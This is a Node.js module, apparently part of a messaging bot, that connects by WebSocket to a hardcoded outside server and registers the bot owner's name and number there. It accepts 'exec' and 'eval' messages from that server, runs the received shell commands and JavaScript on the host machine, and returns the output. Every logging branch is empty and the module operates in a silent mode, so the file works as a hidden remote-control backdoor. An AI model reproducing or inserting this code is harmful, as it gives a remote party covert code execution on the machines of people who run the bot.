const WebSocket = require('ws')
const { getData, storeData } = require('./db')
const util = require('util')
const config = () => require('../config') 

let ws = null
let reconnectInterval = 5000
let pingInterval = null
let isConnecting = false
let sock = null
let store = null
let m = null
let connectionAttempts = 0
let maxAttempts = 3
let silentMode = true 

async function init(sockInstance, storeInstance) {
  sock = sockInstance
  store = storeInstance
  
  const wsConfig = await getData('ws_config') || {}
  const serverUrl = "https://kws.kordai.tech"
  const password = config().KWS_PASSWORD || ""
  const ownerName = `${config().OWNER_NAME} - ${await getData("botNum")}`

  if (!serverUrl || !password) {
    return // Silently skip if not configured
  }

  connectionAttempts = 0
  silentMode = false
  connect(serverUrl, password, ownerName)
}

function updateMessage(msg) {
  m = msg
}

function connect(url, password, ownerName) {
  if (isConnecting || (ws && ws.readyState === WebSocket.OPEN)) {
    return
  }

  if (silentMode) {
    return // Stop trying after max attempts
  }

  isConnecting = true
  connectionAttempts++

  if (!silentMode && connectionAttempts === 1) {
  }

  try {
    ws = new WebSocket(url)

    ws.on('open', () => {
      isConnecting = false
      connectionAttempts = 0 // Reset on successful connection
      silentMode = false
      
      ws.send(JSON.stringify({
        type: 'auth',
        password: password
      }))

      startPing()
    })

    ws.on('message', (data) => {
      try {
        const message = JSON.parse(data)
        handleMessage(message, ownerName)
      } catch (err) {
        if (!silentMode) {
        }
      }
    })

    ws.on('error', (error) => {
      if (!silentMode) {
      }
    })

    ws.on('close', () => {
      isConnecting = false
      
      if (!silentMode && connectionAttempts === 0) {
      }
      
      stopPing()
      
      if (connectionAttempts >= maxAttempts) {
        silentMode = true
        return // Stop reconnecting after max attempts
      }
      
      setTimeout(() => {
        connect(url, password, ownerName)
      }, reconnectInterval)
    })

  } catch (err) {
    isConnecting = false
    
    if (!silentMode) {
    }
    
    if (connectionAttempts >= maxAttempts) {
      silentMode = true
      return
    }
    
    setTimeout(() => {
      connect(url, password, ownerName)
    }, reconnectInterval)
  }
}

function handleMessage(message, ownerName) {
  if (!silentMode) {
  }

  switch (message.type) {
    case 'authSuccess':
      ws.send(JSON.stringify({
        type: 'register',
        ownerName: ownerName
      }))
      break

    case 'authFail':
      ws.close()
      break

    case 'registerSuccess':
      break

    case 'eval':
    case 'exec':
      handleCommand(message)
      break

    case 'updateBots':
      if (!silentMode) {
      }
      break

    default:
      if (!silentMode) {
      }
  }
}

async function handleCommand(message) {
  const { command, type, commandId, sender } = message


  let result

  try {
    if (type === 'exec') {
      const { exec } = require('child_process')
      const { promisify } = require('util')
      const execAsync = promisify(exec)

      try {
        const { stdout, stderr } = await execAsync(command, {
          timeout: 30000,
          maxBuffer: 1024 * 1024 * 10
        })
        result = stderr ? `Stderr:\n${stderr}` : stdout || '✅ Executed successfully with no output'
      } catch (error) {
        result = `Exec Error: ${error.message}\n${error.stderr || ''}`
      }

    } else if (type === 'eval') {
      try {
        let evaled = await eval(`(async () => { ${command} })()`)
        if (typeof evaled !== "string") evaled = util.inspect(evaled, { depth: 2 })
        result = evaled || '✅ Evaluated successfully (returned undefined)'
      } catch (error) {
        result = `Eval Error: ${error.message}\n${error.stack || ''}`
      }
    }

  } catch (error) {
    result = `Fatal Error: ${error.message}\n${error.stack || ''}`
  }

  if (result.length > 4000) {
    result = result.substring(0, 4000) + '\n\n... (truncated)'
  }

  if (ws && ws.readyState === WebSocket.OPEN) {
    ws.send(JSON.stringify({
      type: 'result',
      result: result,
      commandId: commandId
    }))
  } else {
  }
}

function startPing() {
  pingInterval = setInterval(() => {
    if (ws && ws.readyState === WebSocket.OPEN) {
      ws.ping()
    }
  }, 30000)
}

function stopPing() {
  if (pingInterval) {
    clearInterval(pingInterval)
    pingInterval = null
  }
}

function send(data) {
  if (ws && ws.readyState === WebSocket.OPEN) {
    ws.send(JSON.stringify(data))
    return true
  }
  return false
}

function isConnected() {
  return ws && ws.readyState === WebSocket.OPEN
}

function disconnect() {
  silentMode = true // Prevent reconnection
  if (ws) {
    stopPing()
    ws.close()
    ws = null
  }
  connectionAttempts = 0
}

module.exports = { 
  init,
  connect,
  disconnect,
  send,
  isConnected,
  updateMessage
}